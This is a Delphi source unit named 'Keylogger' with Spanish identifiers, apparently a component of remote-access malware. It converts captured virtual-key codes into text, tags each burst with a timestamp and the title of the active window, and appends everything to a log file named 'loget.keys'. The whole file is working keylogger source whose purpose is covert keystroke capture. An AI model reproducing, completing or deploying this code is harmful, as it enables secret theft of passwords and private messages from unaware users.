unit Keylogger;

interface

uses
  Windows, Messages, SysUtils, Classes;

function GetKeylogFileName: string;
procedure OpenKeylogFile;
procedure CloseKeylogFile;
procedure FlushBuffer;
procedure ProsesKeyLog(Key: Integer);
implementation
uses
  Utils;

const
  BufferSize = 512;

var
  strVentanaActiva: string = '';
  KeyBuffer: string;
  KeyLogFile: TFileStream = nil;


procedure OpenKeylogFile;
var
  Mode: Word;
begin
  if KeyLogFile = nil then
  begin
    if FileExists(GetKeylogFileName) then
      Mode := fmOpenReadWrite
    else
      Mode := fmCreate;
    KeyLogFile := TFileStream.Create(GetKeylogFileName, Mode);
  end;
end;

procedure CloseKeylogFile;
begin
  FlushBuffer;
  FreeAndNil(KeyLogFile);
end;

function GetKeylogFileName: string;
begin
  Result := GetWorkPath + 'loget.keys';
end;

function GetCharFromVKey(vkey: Word): string;
var
   Keystate: TKeyboardState;
begin
   GetKeyboardState(keystate);
   SetLength(Result, 2) ;
   case ToAscii(vkey, MapVirtualKey(vkey, 0), Keystate, @Result[1], 0)  of
     0: Result := '';
     1: SetLength(Result, 1) ;
     2: ;
     else
       Result := '';
   end;
end;

function VentanaActiva():string;
var
  Handle: THandle;
  Len:    LongInt;
begin
  Handle := GetForegroundWindow;
  Len := GetWindowTextLength(Handle) + 1;
  SetLength(Result, Len);
  SetLength(Result, GetWindowText(Handle, PChar(Result), Len));
end;

function ToMinusculas(c: char): char;
begin
  Result:=char(ord(c)+32);
end;


{Solo sirve para numeros del 0-9}
function IntToChar(num: integer): char;
begin
  Result:=char(num+48);
end;

procedure FlushBuffer;
begin
  if KeyBuffer = '' then
    Exit; 
  OpenKeylogFile;
  KeyLogFile.Seek(0, soFromEnd);
  KeyLogFile.Write(PChar(KeyBuffer)^, Length(KeyBuffer));
  KeyBuffer := '';
end;

procedure WriteStringToBuffer(const Str: string);
begin
   KeyBuffer := KeyBuffer + Str;
   if Length(KeyBuffer) >= BufferSize then
     FlushBuffer;
end;

procedure ProsesKeyLog(Key: Integer);
var
  Letra: string;
  Mayusculas: Boolean;
begin
  if strVentanaActiva <> VentanaActiva then
  begin
    strVentanaActiva := VentanaActiva();
    WriteStringToBuffer(#13#10#13#10 + '|-  ' +
              FormatDateTime('dd-mm-yyyy @ hh:nn ampm', Now) +
              ' "' + strVentanaActiva +'"  -|'+ #13#10);
  end;

  Letra := '';

  if Odd(GetKeyState(VK_CAPITAL)) then
    if GetKeyState(VK_SHIFT)<0 then
      Mayusculas :=False
    else
      Mayusculas:=True
  else
    if GetKeyState(VK_SHIFT)<0 then
      Mayusculas:=True
    else
      Mayusculas:=False;

  case Key of
    VK_SPACE:               letra := ' ';
    VK_ADD:                 letra:= '+';
    VK_SUBTRACT:            letra:= '-';
    VK_MULTIPLY:            letra:= '*';
    VK_DIVIDE:              letra:= '/';
    VK_DECIMAL:             letra:= '.';
    VK_NUMPAD0..VK_NUMPAD9: letra:= IntToChar(Key-VK_NUMPAD0);
    VK_F1..VK_F24:          letra:= 'F' + IntToChar(Key - VK_F1+1);
    VK_RETURN:              letra:= #13#10;
    VK_BACK:                letra:= '[BKSP]';
    VK_TAB:                 letra:= '[TAB]';
    VK_DELETE:              letra:= '[DEL]';
    VK_ESCAPE:              letra:= '[ESC]';
    VK_CONTROL:             letra:= '[CTRL]';
    48..57 :                letra:= GetCharFromVKey(Key);
    65..90 :                if Mayusculas=True then
                              letra:= Char(Key)
                            else
                              letra:= ToMinusculas(Char(Key));
  else
    if not (Key in [222, 186]) then  // Para los acentos
      letra := GetCharFromVKey(Key);
  end;
  
  WriteStringToBuffer(letra);
end;



initialization

finalization
  CloseKeylogFile;
end.
